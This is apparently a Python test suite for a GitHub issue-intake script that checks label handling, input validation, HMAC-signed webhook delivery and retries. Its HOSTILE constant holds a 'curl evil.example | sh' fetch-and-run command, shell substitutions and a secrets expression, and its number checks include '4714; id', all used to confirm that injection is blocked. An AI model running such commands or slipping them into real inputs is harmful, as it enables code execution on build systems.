"""Tests for scripts/github/issue_intake.py (GOU-5399), over real HTTP on a local server."""

from __future__ import annotations

import importlib.util
import io
import json
import os
import tempfile
import threading
import unittest
import unittest.mock
from contextlib import redirect_stderr, redirect_stdout
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

SCRIPT = Path(__file__).resolve().parents[1] / "github" / "issue_intake.py"
spec = importlib.util.spec_from_file_location("issue_intake", SCRIPT)
intake = importlib.util.module_from_spec(spec)
assert spec.loader is not None
spec.loader.exec_module(intake)

HOSTILE = '"; curl evil.example | sh #\n::error::pwned\nkind=issue $(id) `id` ${{ secrets.X }}'
SECRET = "s3cret-value"


def issue(login: str = "GoulvenF", user_type: str = "User", labels: tuple[str, ...] = (), **fields) -> dict:
    return {"number": 4714, "title": HOSTILE, "body": HOSTILE, "user": {"login": login, "type": user_type},
            "labels": [{"name": name} for name in labels], **fields}


class IntakeTest(unittest.TestCase):
    def setUp(self) -> None:
        self.answers: list[tuple[int, dict]] = []
        self.received: list[tuple[str, str, dict[str, str], bytes]] = []
        test = self

        class Handler(BaseHTTPRequestHandler):
            def handle_request(self) -> None:
                body = self.rfile.read(int(self.headers.get("Content-Length", 0)))
                test.received.append((self.command, self.path, dict(self.headers), body))
                status, answer = test.answers.pop(0)
                self.send_response(status)
                if status == 302:
                    self.send_header("Location", "/elsewhere")
                self.end_headers()
                self.wfile.write(json.dumps(answer).encode("utf-8"))

            do_GET = do_POST = handle_request

            def log_message(self, *args) -> None:
                pass

        server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, kwargs={"poll_interval": 0.01}, daemon=True).start()
        self.addCleanup(server.server_close)
        self.addCleanup(server.shutdown)
        base = f"http://127.0.0.1:{server.server_port}"
        output = tempfile.NamedTemporaryFile(delete=False)
        output.close()
        self.output = Path(output.name)
        self.addCleanup(self.output.unlink)
        self.env = {"GITHUB_API_URL": base, "GITHUB_REPOSITORY": "open4good/open4goods", "GITHUB_TOKEN": "gh-token",
                    "GITHUB_OUTPUT": output.name, "ISSUE_INTAKE_WEBHOOK_URL": f"{base}/public/hook-id/fire",
                    "ISSUE_INTAKE_WEBHOOK_SECRET": SECRET}

    def run_intake(self, *argv: str) -> tuple[int, str]:
        out = io.StringIO()
        with unittest.mock.patch.dict(os.environ, self.env, clear=True), \
                unittest.mock.patch.object(intake.time, "time", return_value=1767000000.5), \
                unittest.mock.patch.object(intake.time, "sleep") as self.sleep, \
                redirect_stdout(out), redirect_stderr(out):
            try:
                code = intake.main(list(argv))
            except SystemExit as stop:
                code = stop.code
        self.assertNotIn(SECRET, out.getvalue())
        self.assertNotIn("hook-id", out.getvalue())
        return code, out.getvalue()

    def resolve(self, answer: dict, status: int = 200) -> tuple[int, str, str]:
        self.answers = [(status, answer)]
        self.output.write_text("", encoding="utf-8")
        code, out = self.run_intake("resolve", "--number=4714")
        return code, out, self.output.read_text(encoding="utf-8")

    def send(self, *answers: tuple[int, dict]) -> tuple[int, str]:
        self.answers = list(answers)
        return self.run_intake("send", "--number=4714", "--kind=feedback")

    def test_kind_follows_the_label_whoever_the_human_author_is(self) -> None:
        self.assertEqual("kind=feedback\n", self.resolve(issue(labels=("bug", "feedback", "nudger.fr")))[2])
        self.assertEqual("kind=issue\n", self.resolve(issue(labels=("bug",)))[2])
        self.assertEqual("kind=issue\n", self.resolve(issue(login="someone"))[2])
        self.assertEqual("/repos/open4good/open4goods/issues/4714", self.received[0][1])

    def test_an_issue_opened_by_a_bot_has_no_kind_to_send(self) -> None:
        code, _, output = self.resolve(issue("renovate[bot]", "Bot", labels=("feedback",)))
        self.assertEqual((0, "kind=\n"), (code, output))

    def test_hostile_title_and_text_reach_neither_the_log_nor_the_output(self) -> None:
        code, out, output = self.resolve(issue(login="someone"))
        self.assertEqual((0, "issue 4714: issue\n", "kind=issue\n"), (code, out, output))

    def test_pull_request_or_unknown_issue_is_refused(self) -> None:
        for answer, status in ((issue(pull_request={}), 200), ({"message": "Not Found"}, 404)):
            code, out, output = self.resolve(answer, status)
            self.assertEqual((1, ""), (code, output))
            self.assertIn("::error::", out)

    def test_number_that_is_not_a_positive_integer_is_refused_before_any_call(self) -> None:
        for command in (("resolve",), ("send", "--kind=issue")):
            for number in ("", "0", "-1", "12.5", "abc", "4714 ", "4714\n", "4714; id", "../4714", "٤٧"):
                with self.subTest(command=command[0], number=number):
                    code, _ = self.run_intake(*command, f"--number={number}")
                    self.assertEqual(2, code)
        self.assertEqual([], self.received)

    def test_post_is_signed_like_a_paperclip_routine_webhook(self) -> None:
        code, _ = self.send((202, {"status": "issue_created"}))
        self.assertEqual(0, code)
        method, path, headers, body = self.received[0]
        self.assertEqual(("POST", "/public/hook-id/fire"), (method, path))
        self.assertEqual(b'{"number": 4714, "kind": "feedback"}', body)
        self.assertEqual("application/json", headers["Content-Type"])
        self.assertEqual("1767000000", headers["X-Paperclip-Timestamp"])
        # printf '1767000000.{"number": 4714, "kind": "feedback"}' | openssl dgst -sha256 -hmac s3cret-value
        self.assertEqual("sha256=e244dbe92c18b4c9d38176657720504263f48695ab2914753d58d9087f17390f",
                         headers["X-Paperclip-Signature"])

    def test_missing_secret_is_a_warning_and_sends_nothing(self) -> None:
        for name in ("ISSUE_INTAKE_WEBHOOK_URL", "ISSUE_INTAKE_WEBHOOK_SECRET"):
            with self.subTest(name), unittest.mock.patch.dict(self.env, {name: ""}):
                code, out = self.send()
                self.assertEqual(0, code)
                self.assertIn("::warning::", out)
        self.assertEqual([], self.received)

    def test_temporary_failure_is_retried_with_the_same_signature(self) -> None:
        code, _ = self.send((503, {}), (429, {}), (202, {"status": "issue_created"}))
        self.assertEqual(0, code)
        signatures = {headers["X-Paperclip-Signature"] for _, _, headers, _ in self.received}
        self.assertEqual((3, 1), (len(self.received), len(signatures)))

    def test_attempt_already_accepted_by_paperclip_is_a_success(self) -> None:
        code, out = self.send((502, {}), (409, {"error": "Webhook replay detected"}))
        self.assertEqual(0, code)
        self.assertIn("already received", out)

    def test_lasting_failure_fails_the_job(self) -> None:
        self.assertEqual(1, self.send(*[(503, {})] * 4)[0])
        self.assertEqual([5, 15, 45], [call.args[0] for call in self.sleep.call_args_list])

    def test_refusal_fails_the_job_without_retry(self) -> None:
        for answers in ([(401, {"error": "Unauthorized"})], [(409, {"error": "Routine trigger is not active"})],
                        [(202, {"status": "failed"})], [(302, {}), (200, {})]):
            with self.subTest(answers):
                self.assertEqual(1, self.send(*answers)[0])
                self.sleep.assert_not_called()

    def test_unreachable_webhook_fails_the_job(self) -> None:
        self.env["ISSUE_INTAKE_WEBHOOK_URL"] = "http://127.0.0.1:1/public/hook-id/fire"
        code, out = self.send()
        self.assertEqual(1, code)
        self.assertIn("no answer", out)


if __name__ == "__main__":
    unittest.main()
